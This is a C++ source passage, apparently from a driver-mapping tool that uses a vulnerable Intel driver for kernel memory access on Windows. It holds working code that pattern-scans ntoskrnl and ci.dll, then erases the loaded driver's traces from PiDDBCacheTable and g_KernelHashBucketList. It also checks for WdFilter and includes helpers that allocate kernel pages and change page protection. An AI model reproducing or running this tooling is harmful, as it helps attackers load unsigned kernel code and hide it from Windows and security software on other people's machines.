		std::cout << "[ClearPiDDBCacheTable] Trying PiDDBCacheTable pattern 3 (Win11 24H2)..." << std::endl;
		PiDDBCacheTablePtr = FindPatternInSectionAtKernel(device_handle, "PAGE", ntoskrnlAddr, 
			(PUCHAR)"\x48\x8D\x1D\x00\x00\x00\x00\x48\x8B\xCB\xE8\x00\x00\x00\x00\x84\xC0", 
			"xxx????xxxx????xx");
		if (PiDDBCacheTablePtr) {
			std::cout << "[ClearPiDDBCacheTable] Found PiDDBCacheTable pattern 3 at: 0x" << std::hex << PiDDBCacheTablePtr << std::dec << std::endl;
		}
	}

	if (!PiDDBLockPtr || !PiDDBCacheTablePtr) {
		std::cout << "[ClearPiDDBCacheTable] Failed to find required patterns" << std::endl;
		std::cout << "[ClearPiDDBCacheTable] PiDDBLockPtr: 0x" << std::hex << PiDDBLockPtr << std::dec << std::endl;
		std::cout << "[ClearPiDDBCacheTable] PiDDBCacheTablePtr: 0x" << std::hex << PiDDBCacheTablePtr << std::dec << std::endl;
		return false;
	}

	std::cout << "[ClearPiDDBCacheTable] PiDDBLock address 0x" << std::hex << PiDDBLockPtr << std::dec << std::endl;
	std::cout << "[ClearPiDDBCacheTable] PiDDBCacheTable address 0x" << std::hex << PiDDBCacheTablePtr << std::dec << std::endl;

	PVOID PiDDBLock = ResolveRelativeAddress(device_handle, (PVOID)PiDDBLockPtr, 3, 7);
	nt::PRTL_AVL_TABLE PiDDBCacheTable = (nt::PRTL_AVL_TABLE)ResolveRelativeAddress(device_handle, (PVOID)PiDDBCacheTablePtr, 6, 10);

	if (!PiDDBLock || !PiDDBCacheTable) {
		std::cout << "[ClearPiDDBCacheTable] Failed to resolve addresses" << std::endl;
		return false;
	}

	std::cout << "[ClearPiDDBCacheTable] Resolved PiDDBLock: 0x" << std::hex << (uintptr_t)PiDDBLock << std::dec << std::endl;
	std::cout << "[ClearPiDDBCacheTable] Resolved PiDDBCacheTable: 0x" << std::hex << (uintptr_t)PiDDBCacheTable << std::dec << std::endl;

	if (!ExAcquireResourceExclusiveLite(device_handle, PiDDBLock, true)) {
		std::cout << "[ClearPiDDBCacheTable] Failed to lock PiDDBCacheTable" << std::endl;
		return false;
	}
	std::cout << "[ClearPiDDBCacheTable] PiDDBLock locked" << std::endl;

	auto n = GetDriverNameW();
	auto timestamp = portable_executable::GetNtHeaders((void*)intel_driver_resource::driver)->FileHeader.TimeDateStamp;

	nt::PiDDBCacheEntry* pFoundEntry = (nt::PiDDBCacheEntry*)LookupEntry(device_handle, PiDDBCacheTable, timestamp, n.c_str());
	if (pFoundEntry == nullptr) {
		kdmLog(L"[-] Not found in cache" << std::endl);
		ExReleaseResourceLite(device_handle, PiDDBLock);
		return false;
	}

	PLIST_ENTRY prev;
	if (!ReadMemory(device_handle, (uintptr_t)pFoundEntry + (offsetof(struct nt::_PiDDBCacheEntry, List.Blink)), &prev, sizeof(_LIST_ENTRY*))) {
		kdmLog(L"[-] Failed to get previous node" << std::endl);
		ExReleaseResourceLite(device_handle, PiDDBLock);
		return false;
	}
	PLIST_ENTRY next;
	if (!ReadMemory(device_handle, (uintptr_t)pFoundEntry + (offsetof(struct nt::_PiDDBCacheEntry, List.Flink)), &next, sizeof(_LIST_ENTRY*))) {
		kdmLog(L"[-] Failed to get next node" << std::endl);
		ExReleaseResourceLite(device_handle, PiDDBLock);
		return false;
	}

	kdmLog(L"[+] Found entry = 0x" << std::hex << pFoundEntry << std::endl);

	if (!WriteMemory(device_handle, (uintptr_t)prev + (offsetof(struct _LIST_ENTRY, Flink)), &next, sizeof(_LIST_ENTRY*))) {
		kdmLog(L"[-] Failed to set next node" << std::endl);
		ExReleaseResourceLite(device_handle, PiDDBLock);
		return false;
	}
	if (!WriteMemory(device_handle, (uintptr_t)next + (offsetof(struct _LIST_ENTRY, Blink)), &prev, sizeof(_LIST_ENTRY*))) {
		kdmLog(L"[-] Failed to set previous node" << std::endl);
		ExReleaseResourceLite(device_handle, PiDDBLock);
		return false;
	}

	if (!RtlDeleteElementGenericTableAvl(device_handle, PiDDBCacheTable, pFoundEntry)) {
		kdmLog(L"[-] Failed to delete from PiDDBCacheTable" << std::endl);
		ExReleaseResourceLite(device_handle, PiDDBLock);
		return false;
	}

	ULONG cacheDeleteCount = 0;
	ReadMemory(device_handle, (uintptr_t)PiDDBCacheTable + (offsetof(struct nt::_RTL_AVL_TABLE, DeleteCount)), &cacheDeleteCount, sizeof(ULONG));
	if (cacheDeleteCount > 0) {
		cacheDeleteCount--;
		WriteMemory(device_handle, (uintptr_t)PiDDBCacheTable + (offsetof(struct nt::_RTL_AVL_TABLE, DeleteCount)), &cacheDeleteCount, sizeof(ULONG));
	}

	ExReleaseResourceLite(device_handle, PiDDBLock);

	kdmLog(L"[+] PiDDBCacheTable cleaned" << std::endl);

	return true;
}

bool intel_driver::ClearKernelHashBucketList(HANDLE device_handle) {
	std::cout << "[ClearKernelHashBucketList] Starting for Windows 10 Build 26100..." << std::endl;
	uint64_t ci = utils::GetKernelModuleAddress("ci.dll");
	if (!ci) {
		std::cout << "[ClearKernelHashBucketList] Failed to find ci.dll module address" << std::endl;
		return false;
	}
	std::cout << "[ClearKernelHashBucketList] ci.dll found at: 0x" << std::hex << ci << std::dec << std::endl;

	uintptr_t sig = 0;
	uintptr_t sig2 = 0;

	std::cout << "[ClearKernelHashBucketList] Trying g_KernelHashBucketList pattern 1 (Win10 22H2+)..." << std::endl;
	sig = FindPatternInSectionAtKernel(device_handle, "PAGE", ci, 
		PUCHAR("\x48\x8B\x1D\x00\x00\x00\x00\xEB\x00\xF7\x43\x40\x00\x20\x00\x00"), 
		"xxx????x?xxxxxxx");
	if (sig) {
		std::cout << "[ClearKernelHashBucketList] Found pattern 1 at: 0x" << std::hex << sig << std::dec << std::endl;
	}

	if (!sig) {
		std::cout << "[ClearKernelHashBucketList] Trying g_KernelHashBucketList pattern 2 (Win11 24H2)..." << std::endl;
		sig = FindPatternInSectionAtKernel(device_handle, "PAGE", ci, 
			PUCHAR("\x48\x8B\x05\x00\x00\x00\x00\x48\x85\xC0\x75\x00\x48\x8D\x0D"), 
			"xxx????xxxx?xxx");
		if (sig) {
			std::cout << "[ClearKernelHashBucketList] Found pattern 2 at: 0x" << std::hex << sig << std::dec << std::endl;
		}
	}

	if (!sig) {
		std::cout << "[ClearKernelHashBucketList] Trying g_KernelHashBucketList pattern 3 (Win10 21H2)..." << std::endl;
		sig = FindPatternInSectionAtKernel(device_handle, "PAGE", ci, 
			PUCHAR("\x4C\x8B\x35\x00\x00\x00\x00\xEB\x00\xF7\x46\x40\x00\x20\x00\x00"), 
			"xxx????x?xxxxxxx");
		if (sig) {
			std::cout << "[ClearKernelHashBucketList] Found pattern 3 at: 0x" << std::hex << sig << std::dec << std::endl;
		}
	}

	if (!sig) {
		std::cout << "[ClearKernelHashBucketList] Failed to find g_KernelHashBucketList pattern" << std::endl;
		std::cout << "[ClearKernelHashBucketList] This may not exist on this Windows version - SKIPPING" << std::endl;
		return false;
	}

	std::cout << "[ClearKernelHashBucketList] Searching for g_HashCacheLock pattern..." << std::endl;
	sig2 = FindPatternAtKernel(device_handle, (uintptr_t)sig - 100, 100, PUCHAR("\x48\x8D\x0D"), "xxx");
	if (sig2) {
		std::cout << "[ClearKernelHashBucketList] Found g_HashCacheLock at: 0x" << std::hex << sig2 << std::dec << std::endl;
	}

	if (!sig2) {
		std::cout << "[ClearKernelHashBucketList] Trying alternative g_HashCacheLock pattern..." << std::endl;
		sig2 = FindPatternAtKernel(device_handle, (uintptr_t)sig - 200, 200, PUCHAR("\x48\x8D\x1D"), "xxx");
		if (sig2) {
			std::cout << "[ClearKernelHashBucketList] Found alt g_HashCacheLock at: 0x" << std::hex << sig2 << std::dec << std::endl;
		}
	}

	if (!sig2) {
		std::cout << "[ClearKernelHashBucketList] Failed to find g_HashCacheLock pattern" << std::endl;
		return false;
	}
	
	std::cout << "[ClearKernelHashBucketList] Resolving addresses..." << std::endl;
	
	const auto g_KernelHashBucketList = ResolveRelativeAddress(device_handle, (PVOID)sig, 3, 7);
	std::cout << "[ClearKernelHashBucketList] g_KernelHashBucketList: 0x" << std::hex << g_KernelHashBucketList << std::dec << std::endl;
	
	const auto g_HashCacheLock = ResolveRelativeAddress(device_handle, (PVOID)sig2, 3, 7);
	std::cout << "[ClearKernelHashBucketList] g_HashCacheLock: 0x" << std::hex << g_HashCacheLock << std::dec << std::endl;

	if (!g_KernelHashBucketList || !g_HashCacheLock)
	{
		std::cout << "[ClearKernelHashBucketList] Failed to resolve addresses" << std::endl;
		return false;
	}

	std::cout << "[ClearKernelHashBucketList] Acquiring lock..." << std::endl;
	std::cout.flush();
	if (!ExAcquireResourceExclusiveLite(device_handle, g_HashCacheLock, true)) {
		std::cout << "[ClearKernelHashBucketList] Failed to acquire lock" << std::endl;
		return false;
	}
	std::cout << "[ClearKernelHashBucketList] Lock acquired successfully" << std::endl;

	nt::HashBucketEntry* prev = (nt::HashBucketEntry*)g_KernelHashBucketList;
	nt::HashBucketEntry* entry = 0;
	if (!ReadMemory(device_handle, (uintptr_t)prev, &entry, sizeof(entry))) {
		kdmLog(L"[-] Failed to read g_KernelHashBucketList first node!" << std::endl);
		ExReleaseResourceLite(device_handle, g_HashCacheLock);
		return false;
	}
	if (!entry) {
		kdmLog(L"[!] g_KernelHashBucketList is empty!" << std::endl);
		ExReleaseResourceLite(device_handle, g_HashCacheLock);
		return true;
	}

	std::wstring wdname = GetDriverNameW();
	std::wstring search_path = GetDriverPath();
	SIZE_T expected_len = (search_path.length() - 2) * 2;

	while (entry) {

		USHORT wsNameLen = 0;
		if (!ReadMemory(device_handle, (uintptr_t)entry + offsetof(nt::HashBucketEntry, DriverName.Length), &wsNameLen, sizeof(wsNameLen)) || wsNameLen == 0) {
			kdmLog(L"[-] Failed to read g_KernelHashBucketList node text length!" << std::endl);
			ExReleaseResourceLite(device_handle, g_HashCacheLock);
			return false;
		}

		if (expected_len == wsNameLen) {
			wchar_t* wsNamePtr = 0;
			if (!ReadMemory(device_handle, (uintptr_t)entry + offsetof(nt::HashBucketEntry, DriverName.Buffer), &wsNamePtr, sizeof(wsNamePtr)) || !wsNamePtr) {
				kdmLog(L"[-] Failed to read g_KernelHashBucketList node text pointer!" << std::endl);
				ExReleaseResourceLite(device_handle, g_HashCacheLock);
				return false;
			}

			auto wsName = std::make_unique<wchar_t[]>((ULONG64)wsNameLen / 2ULL + 1ULL);
			if (!ReadMemory(device_handle, (uintptr_t)wsNamePtr, wsName.get(), wsNameLen)) {
				kdmLog(L"[-] Failed to read g_KernelHashBucketList node text!" << std::endl);
				ExReleaseResourceLite(device_handle, g_HashCacheLock);
				return false;
			}

			size_t find_result = std::wstring(wsName.get()).find(wdname);
			if (find_result != std::wstring::npos) {
				kdmLog(L"[+] Found in g_KernelHashBucketList: " << std::wstring(&wsName[find_result]) << std::endl);
				nt::HashBucketEntry* Next = 0;
				if (!ReadMemory(device_handle, (uintptr_t)entry, &Next, sizeof(Next))) {
					kdmLog(L"[-] Failed to read g_KernelHashBucketList next node pointer!" << std::endl);
					ExReleaseResourceLite(device_handle, g_HashCacheLock);
					return false;
				}

				if (!WriteMemory(device_handle, (uintptr_t)prev, &Next, sizeof(Next))) {
					kdmLog(L"[-] Failed to write g_KernelHashBucketList previous node pointer!" << std::endl);
					ExReleaseResourceLite(device_handle, g_HashCacheLock);
					return false;
				}

				if (!FreePool(device_handle, (uintptr_t)entry)) {
					kdmLog(L"[-] Failed to free g_KernelHashBucketList node memory!" << std::endl);
					ExReleaseResourceLite(device_handle, g_HashCacheLock);
					return false;
				}
				kdmLog(L"[+] g_KernelHashBucketList cleaned" << std::endl);
				ExReleaseResourceLite(device_handle, g_HashCacheLock);
				return true;
			}
		}
		prev = entry;
		if (!ReadMemory(device_handle, (uintptr_t)entry, &entry, sizeof(entry))) {
			kdmLog(L"[-] Failed to read g_KernelHashBucketList next node!" << std::endl);
			ExReleaseResourceLite(device_handle, g_HashCacheLock);
			return false;
		}
	}

	ExReleaseResourceLite(device_handle, g_HashCacheLock);
	return false;
}

bool intel_driver::ClearWdFilterDriverList(HANDLE device_handle) {
	auto WdFilter = utils::GetKernelModuleAddress("WdFilter.sys");
	if (!WdFilter) {
		kdmLog(L"[+] WdFilter.sys not loaded, skipping cleanup" << std::endl);
		return true;
	}

	kdmLog(L"[+] WdFilter.sys found, ClearWdFilterDriverList not implemented in library mode" << std::endl);
	return true;
}

uint64_t intel_driver::MmAllocateIndependentPagesEx(HANDLE device_handle, uint32_t size) {
	if (!size)
		return 0;

	uint64_t kernel_MmAllocateIndependentPagesEx = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "MmAllocateIndependentPagesEx");

	if (!kernel_MmAllocateIndependentPagesEx) {
		kdmLog(L"[!] Failed to find MmAllocateIndependentPagesEx, using AllocatePool" << std::endl);
		return AllocatePool(device_handle, nt::POOL_TYPE::NonPagedPool, size);
	}

	uint64_t allocated_pages = 0;
	if (!CallKernelFunction(device_handle, &allocated_pages, kernel_MmAllocateIndependentPagesEx, size, -1, 0, 0))
		return 0;

	return allocated_pages;
}

bool intel_driver::MmFreeIndependentPages(HANDLE device_handle, uint64_t address, uint32_t size) {
	if (!address)
		return false;

	uint64_t kernel_MmFreeIndependentPages = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "MmFreeIndependentPages");

	if (!kernel_MmFreeIndependentPages) {
		kdmLog(L"[!] Failed to find MmFreeIndependentPages, using FreePool" << std::endl);
		return FreePool(device_handle, address);
	}

	uint64_t result = 0;
	return CallKernelFunction(device_handle, &result, kernel_MmFreeIndependentPages, address, size);
}

BOOLEAN intel_driver::MmSetPageProtection(HANDLE device_handle, uint64_t address, uint32_t size, ULONG new_protect) {
	if (!address)
		return FALSE;

	uint64_t kernel_MmSetPageProtection = GetKernelModuleExport(device_handle, utils::GetKernelModuleAddress("ntoskrnl.exe"), "MmSetPageProtection");

	if (!kernel_MmSetPageProtection) {
		kdmLog(L"[!] Failed to find MmSetPageProtection" << std::endl);
		return FALSE;
	}

	BOOLEAN set_prot_status = 0;
	if (!CallKernelFunction(device_handle, &set_prot_status, kernel_MmSetPageProtection, address, size, new_protect))
		return FALSE;

	return set_prot_status;
}
